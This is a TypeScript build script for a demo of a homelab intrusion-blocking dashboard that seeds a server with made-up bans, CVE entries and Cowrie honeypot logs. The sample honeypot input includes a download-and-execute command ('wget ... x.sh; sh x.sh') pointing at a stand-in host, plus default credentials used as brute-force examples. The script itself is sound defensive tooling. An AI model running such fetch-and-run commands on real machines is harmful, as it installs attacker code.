// Builds the online demo into dist-demo/: the real pages, with sample data taken from the real server while it runs on a made-up homelab.
// So a new page is in the demo as soon as it is in the app. Give it something to show by adding to sample() below.
import { cpSync, mkdirSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { stripTypeScriptTypes } from 'node:module';
import type { AddressInfo } from 'node:net';
import { randomBytes } from 'node:crypto';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { DatabaseSync } from 'node:sqlite';
import { createHandler } from '../server/app.ts';
import type { Attack } from '../server/attacks.ts';
import { lasts } from '../server/bans.ts';
import { openDb } from '../server/db.ts';
import type { Engine } from '../server/engines.ts';
import { openSettings, openVault } from '../server/settings.ts';
import { keep } from '../server/honeypot.ts';
import { addStops } from '../server/stops.ts';
import { asked, type Demo } from '../web/demo/demo.ts';

const root = new URL('../', import.meta.url).pathname, HOUR = 3_600_000;
const read = (f: string) => readFileSync(join(root, f), 'utf8');
type Call = (path: string, body?: unknown) => Promise<{ status: number; body: any }>;

/** The made-up homelab. Only addresses that are reserved for examples. */
async function sample(db: DatabaseSync, call: Call): Promise<void> {
  const now = Date.now(), nets = ['203.0.113', '198.51.100', '192.0.2'], from = ['NL', 'BR', 'US', 'VN', 'IN', 'DE', 'CN', 'RU', 'FR', 'SG'];
  const kinds: [string, string, string, number][] = [ // engine, reason, scenario, attempts
    ['honeypot', 'Tried SSH logins', 'homelab/honeypot', 14], ['honeypot', 'Tried Telnet logins', 'homelab/honeypot', 5], ['honeypot', 'Asked for /.env', 'homelab/honeypot', 3], ['wings', 'Looked for weak spots on a website', 'crowdsecurity/http-probing', 11],
    ['honeypot', 'Tried Remote Desktop', 'homelab/honeypot', 22], ['plex', 'Failed Plex logins', 'homelab/plex-bf', 6], ['honeypot', 'Opened Redis', 'homelab/honeypot', 1], ['wings', 'Tried SSH logins', 'crowdsecurity/ssh-bf', 9], ['wings', 'Tried a known security hole (NemesIIS, CVE-2026-142748)', 'crowdsecurity/vpatch-CVE-2026-142748', 2], ['nottoday', 'Guessed at the NotToday sign-in', 'nottoday/sign-in', 6]];
  const ban = db.prepare('INSERT OR IGNORE INTO bans VALUES (?, ?, ?, ?, ?, ?, ?, ?)'), caught = db.prepare('INSERT OR IGNORE INTO catches VALUES (?, ?, ?, ?, ?, ?)'), past = db.prepare('INSERT INTO history (at, target, text, who) VALUES (?, ?, ?, ?)');
  for (const [name, live, sources] of [['Honeypot host', true, ['honeypot']], ['Media server', true, ['honeypot', 'wings', 'plex']], ['Websites', true, ['honeypot', 'wings']], ['Desktops', false, ['honeypot']]] as const) {
    await call('/api/servers/add', { name, kind: name === 'Websites' ? 'cloudflare' : 'linux' });
    const { id: s } = db.prepare('SELECT max(id) AS id FROM servers').get() as { id: number };
    if (name === 'Websites') await call('/api/servers/challenge', { id: s, on: true });
    if (live) await call('/api/servers/mode', { id: s, live });
    for (const source of sources) await call('/api/link', { source, server: s, on: true });
    db.prepare('UPDATE servers SET seen = ?, applied = 20, stopped = ?, day = ? WHERE id = ?').run(now + 5 * 60_000, [12, 418, 96, 31][s - 1], new Date().toLocaleDateString('sv'), s);
  }
  await call('/api/lists/save', { name: 'My own list', use: 'block', typed: '203.0.113.200\n198.51.100.128/27' });
  await call('/api/never/add', { target: '203.0.113.250', note: 'Office' });
  await call('/api/never/add', { target: '198.51.100.250', note: 'Monitoring service' });
  db.prepare("INSERT INTO allowlists (source, name, note, entries) VALUES ('wings', 'friends', 'People who play here', ?)").run(JSON.stringify([{ value: '203.0.113.251', note: 'Sam', until: 0 }, { value: '198.51.100.252', note: 'Robin', until: now + 12 * 24 * HOUR }]));
  await call('/api/block', { target: '192.0.2.240/29', hours: 168, reason: 'Scans every night', servers: [1, 2, 3] });
  for (const name of ['Microsoft .NET', 'Confluence', 'Jellyfin', 'WordPress']) await call('/api/software/add', { name });
  await call('/api/keys/add', { name: 'Home Assistant', scope: 'read' });
  await call('/api/people/add', { email: 'sam@example.com', name: 'Sam' });
  await call('/api/settings', { APP_HOSTNAME: 'nottoday.example.com', SMTP_HOST: 'smtp.example.com', SMTP_FROM: 'nottoday@example.com', ALERT_EMAILS: 'alex@example.com' });
  await call('/api/backups/make', {});
  db.exec('DELETE FROM history'); // setting all this up isn't worth showing
  const names: Record<string, string> = { honeypot: 'Honeypot', wings: 'Wings', plex: 'Plex', nottoday: 'NotToday' };
  for (let i = 27; i >= 0; i--) {
    const [engine, reason, scenario, n] = kinds[i % kinds.length], value = `${nets[i % 3]}.${(i * 47 + 66) % 200 + 1}`, country = from[(i * 7) % from.length], since = now - i * 8 * 60_000 - 90_000;
    ban.run(engine, value, since + 4 * HOUR, since, reason, scenario, n + (i % 3), country);
    if (i % 6 === 1) ban.run('wings', value, since + 4 * HOUR + 60_000, since + 60_000, 'Looked for weak spots on a website', 'crowdsecurity/http-probing', 4, country);
    past.run(since, value, `Caught by ${names[engine]}: ${reason}`, '');
  }
  // Some came back after an earlier block, so theirs lasts longer.
  for (const [i, { value, since }] of (db.prepare("SELECT value, since FROM bans WHERE source = 'honeypot' ORDER BY since DESC LIMIT 12").all() as { value: string; since: number }[]).entries()) if (i % 4 === 1) {
    const times = 2 + (i % 3), until = since + lasts(times, 30);
    db.prepare("INSERT INTO repeats VALUES (?, 'honeypot', ?, ?, ?)").run(value, times, until, since + 4 * HOUR);
    db.prepare("UPDATE bans SET until = ? WHERE value = ? AND source = 'honeypot'").run(until, value);
  }
  db.exec("UPDATE servers SET traffic = 1 WHERE id = 2; UPDATE servers SET countries = 'KP', lands = 1 WHERE name = 'Websites'; UPDATE servers SET countries = 'BY,KP', lands = 560 WHERE name = 'Desktops'");
  const visit = db.prepare('INSERT INTO traffic VALUES (?, ?, ?, ?, ?, ?)'), day = new Date().toLocaleDateString('sv');
  for (let i = 1; i < 60; i++) { const bad = i % 4 === 0; visit.run(day, ['server:2', 'site:photos.example.com', 'site:example.com'][i % 3], `${nets[i % 3]}.${i * 3}`, i % 3 ? from[i % from.length] : '', bad ? 0 : Math.round(2400 / i), bad ? i * 7 : 0); }
  past.run(now - 80_000, 'Media server', 'Started blocking', 'Alex');
  past.run(now - 60_000, '192.0.2.240/29', 'Blocked by hand', 'Sam');
  // By the hour for two days, and once a day before that.
  for (let i = 0; i < 48; i++) addStops(db, 2, 12 + (i * 7) % 19 + (i % 11 === 4 ? 24 : 0), now - i * HOUR);
  for (let i = 2; i < 390; i++) addStops(db, 2, 380 + (i * 137) % 260 + (i % 17 === 5 ? 420 : 0), now - i * 24 * HOUR);
  const attack = db.prepare("INSERT INTO attacks (source, alert, at, value, country, network, reason, scenario, attempts, banned, raised) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, '')"), hosts = ['Example Hosting', 'Example Telecom', 'Example Cloud'];
  for (let i = 0; i < 1400; i++) {
    const [engine, reason, scenario, n] = kinds[(i * 7) % kinds.length], at = now - HOUR - Math.round((i + Math.sin(i / 9) * 6) * 0.5 * HOUR), value = `${nets[i % 3]}.${(i * 37) % 254 + 1}`, country = from[(i * i) % from.length];
    caught.run(at, engine, value, country, reason, scenario);
    attack.run(engine, i + 1, at, value, country, hosts[i % 3], reason, scenario, n + (i % 5), Number(i % 9 !== 0));
  }
  for (const [i, b] of (db.prepare("SELECT * FROM bans WHERE source <> '@hand'").all() as { source: string; value: string; since: number; country: string; reason: string; scenario: string; attempts: number }[]).entries()) attack.run(b.source, 1401 + i, b.since, b.value, b.country, hosts[i % 3], b.reason, b.scenario, b.attempts, 1);
  db.exec("UPDATE attacks SET service = CASE WHEN reason LIKE '%SSH%' THEN 'ssh' WHEN reason LIKE '%Telnet%' THEN 'telnet' WHEN reason LIKE '%Plex%' THEN 'plex' WHEN reason LIKE '%Redis%' THEN 'redis' WHEN reason LIKE '%Remote%' THEN 'rdp' ELSE 'http' END");
  db.exec("UPDATE attacks SET cve = 'CVE-2026-142748' WHERE scenario LIKE '%CVE-2026-142748'");
  for (const [name, id, turn] of [['Log4Shell, CVE-2021-44228', 'CVE-2021-44228', 1], ['CVE-2023-22515', 'CVE-2023-22515', 3]] as const) db.prepare("UPDATE attacks SET cve = ?, scenario = ?, reason = ? WHERE cve <> '' AND id / 10 % 5 = ?").run(id, `crowdsecurity/${id}`, `Tried a known security hole (${name})`, turn);
  const hole = db.prepare('INSERT INTO cves VALUES (?, ?, ?, ?, ?)'), rule = db.prepare('INSERT INTO cve_rules VALUES (?, ?, ?, ?)');
  for (const [id, name, product, added, ransom, log, waf] of [['CVE-2026-142748', 'Microsoft .NET Framework Code Injection Vulnerability', 'Microsoft .NET Framework', '2026-12-09', 1, 0, 1], ['CVE-2021-44228', 'Apache Log4j2 Remote Code Execution Vulnerability', 'Apache Log4j2', '2021-12-10', 1, 1, 0],
    ['CVE-2023-22515', 'Atlassian Confluence Data Center and Server Broken Access Control Vulnerability', 'Atlassian Confluence', '2023-10-05', 1, 1, 0], ['CVE-2023-4966', 'Citrix NetScaler ADC and NetScaler Gateway Buffer Overflow Vulnerability', 'Citrix NetScaler', '2023-10-18', 1, 0, 0]] as const) {
    hole.run(id, name, product, added, ransom);
    if (log) rule.run(id, `crowdsecurity/${id}`, 0, name);
    if (waf) rule.run(id, `crowdsecurity/vpatch-${id}`, 1, name);
  }
  db.exec("INSERT OR IGNORE INTO places SELECT value, max(country) FROM (SELECT value, country FROM catches UNION ALL SELECT value, country FROM bans) WHERE country <> '' GROUP BY value");
  // What they did on the honeypot, written the way Cowrie writes it.
  const users = ['root', 'admin', 'root', 'ubuntu', 'root', 'test', 'user'], words = ['123456', 'admin', 'password', '123456', 'root', 'qwerty', '12345678', '1234'], typed = ['uname -a', 'cat /proc/cpuinfo | grep name | wc -l', 'uname -a', 'cd /tmp; wget http://files.example.net/x.sh; sh x.sh', 'ls -la /home', 'free -m', 'whoami'];
  const visitors = db.prepare("SELECT value, since AS at FROM bans WHERE source = 'honeypot' UNION ALL SELECT * FROM (SELECT value, at FROM catches WHERE source = 'honeypot' ORDER BY at DESC LIMIT 500)").all() as { value: string; at: number }[];
  keep(db, visitors.flatMap(({ value, at }, i) => {
    const line = (n: number, o: object) => JSON.stringify({ src_ip: value, dst_port: i % 5 ? 22 : 23, timestamp: new Date(at - 60_000 + n * 900).toISOString(), ...o });
    return [line(0, { eventid: 'cowrie.session.connect' }), ...Array.from({ length: 1 + (i % 6) }, (_, n) => line(1 + n, { eventid: 'cowrie.login.failed', username: users[(i + n * 3) % 7], password: words[(i * 3 + n) % 8] })),
      ...(i % 3 ? [] : Array.from({ length: 1 + (i % 4) }, (_, n) => line(10 + n, { eventid: 'cowrie.command.input', input: typed[(i + n) % 7] })))];
  }));
}

/** Every path the pages ask for, answered by the real server. */
export async function demoData(): Promise<Demo> {
  const dir = join(tmpdir(), `nt-demo-${process.pid}`), password = randomBytes(12).toString('hex'), db = openDb(':memory:'), now = Date.now();
  const engines = [['honeypot', 'Honeypot'], ['wings', 'Wings'], ['plex', 'Plex'], ['nottoday', 'NotToday']].map(([id, name]): Engine => ({ id, name, url: 'http://192.0.2.10:8080', user: '', password: '', error: '', answered: now, metrics: '', reading: { lines: 48_210, at: now } }));
  const env = { APP_PASSWORD: password, BACKUP_DIR: join(dir, 'backups'), PROTECTION: 'crowdsec', PROTECTION_DIR: join(dir, 'protection'), CONFIG_INSTANCES_0_ID: 'honeypot', CONFIG_INSTANCES_0_NAME: 'Honeypot', CONFIG_INSTANCES_0_LAPI_URL: 'http://192.0.2.10:8080' };
  const s = createServer(createHandler({ db, engines, settings: openSettings(db, env, openVault(db, randomBytes(16).toString('hex'))), doFetch: () => Promise.reject(new Error('offline')) }));
  await new Promise<void>((r) => s.listen(0, '127.0.0.1', r));
  let cookie = '';
  const call: Call = async (path, body) => {
    const r = await fetch(`http://127.0.0.1:${(s.address() as AddressInfo).port}${path}`, { headers: { cookie, 'content-type': 'application/json' }, ...(body === undefined ? {} : { method: 'POST', body: JSON.stringify(body) }) }), text = await r.text();
    cookie = r.headers.getSetCookie()[0]?.split(';')[0] ?? cookie;
    return { status: r.status, body: /^[[{]/.test(text) ? JSON.parse(text) : text };
  };
  try {
    await call('/api/login', { password });
    const { invite } = (await call('/api/people/add', { email: 'alex@example.com', name: 'Alex' })).body;
    await call('/api/login/invite', { invite, password });
    await sample(db, call);
    db.prepare("UPDATE sessions SET ip = '203.0.113.250', agent = 'Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0'").run();
    const paths = new Set(readdirSync(join(root, 'web/src')).filter((f) => f.endsWith('.ts')).flatMap((f) => [...read(`web/src/${f}`).matchAll(/['"`](\/api\/[\w/-]+)['"`]/g)].map((m) => m[1])));
    const answers: Demo['answers'] = {};
    paths.delete('/api/honeypot/line'); // makes a real key
    for (const p of [...paths].sort()) { const r = await call(p); if (r.status === 200 && typeof r.body === 'object') answers[p] = r.body; }
    const at = answers['/api/state'] as { me: string; meHome: boolean; honeypot: object; bans: { value: string }[] };
    at.me = '203.0.113.250'; at.meHome = false;
    answers['/api/honeypot/line'] = { line: `restrict,command="tail -q -n +1 -F /srv/honeypot/logs/cowrie.json /srv/honeypot/logs/opencanary.json" ssh-ed25519 (your own key) nottoday` };
    Object.assign(answers['/api/protection'] as object, { wall: '', stopped: 12, caught: 3, last: { at: now - 25 * 60_000, kind: 'attack', address: '203.0.113.88' } });
    Object.assign(at, { cti: true, ratings: Object.fromEntries(at.bans.filter((b) => !b.value.includes('/')).slice(0, 12).flatMap((b, i) => (i % 3 ? [] : [[b.value, ['malicious', 'suspicious', 'malicious', 'known'][i / 3]]]))) });
    Object.assign(at.honeypot, { set: true, status: 'connected', error: '' }); // nothing real to connect to
    const ask = async (path: string, body: unknown) => { answers[asked(path, body)] = (await call(path, body)).body; };
    // Every country with every scenario, and every country with every engine. The demo leaves the engine out when someone picks a scenario: each has its own.
    const list = (sql: string) => ['', ...(db.prepare(sql).all() as { v: string }[]).map((x) => x.v)], lands = list("SELECT DISTINCT country AS v FROM catches WHERE country <> ''"), rules = list('SELECT DISTINCT scenario AS v FROM catches');
    for (const hours of [24, 168, 720, 8760, 0]) {
      await ask('/api/honeypot', { hours });
      for (const country of lands) for (const [scenario, source] of [...rules.map((r) => [r, '']), ...engines.map((e) => ['', e.id])]) await ask('/api/overview', { hours, country, scenario, source });
    }
    for (const { value } of at.bans) await ask('/api/address', { target: value });
    return { made: Date.now(), answers, stops: db.prepare('SELECT at, sum(n) AS n FROM stops GROUP BY at').all() as Demo['stops'], attacks: db.prepare('SELECT * FROM attacks ORDER BY at DESC').all() as Attack[] };
  } finally { s.close(); s.closeAllConnections(); rmSync(dir, { recursive: true, force: true }); }
}

export async function build(out: string): Promise<void> {
  rmSync(out, { recursive: true, force: true });
  const js = (s: string) => stripTypeScriptTypes(s).replace(/(from\s*'[^']+|import\('[^']+)\.ts'/g, "$1.js'"); // GitHub Pages serves .ts as a video
  for (const d of ['web/src', 'web/demo', 'lib']) {
    mkdirSync(join(out, d), { recursive: true });
    for (const f of readdirSync(join(root, d))) {
      if (/^\w+\.ts$/.test(f) && f !== 'net.ts') writeFileSync(join(out, d, f.replace(/ts$/, 'js')), js(read(`${d}/${f}`)));
      else if (/\.(js|css|svg|png|json|woff2|txt)$/.test(f)) cpSync(join(root, d, f), join(out, d, f));
    }
  }
  const version = (process.env.DEMO_VERSION ?? '').replace(/[^\w.-]/g, '');
  const page = read('web/index.html').replace('<html ', `<html data-version="${version}" `).replace('src="web/src/main.ts"', 'src="web/src/main.js"')
    .replace('  <script type="module"', '  <script type="module" src="web/demo/demo.js"></script>\n  <script type="module"');
  for (const f of ['index.html', '404.html']) writeFileSync(join(out, f), page);
  writeFileSync(join(out, '.nojekyll'), '');
  writeFileSync(join(out, 'demo.json'), JSON.stringify(await demoData()));
}

if (import.meta.main) { await build(join(root, 'dist-demo')); console.log('The demo is in dist-demo/.'); process.exit(0); }
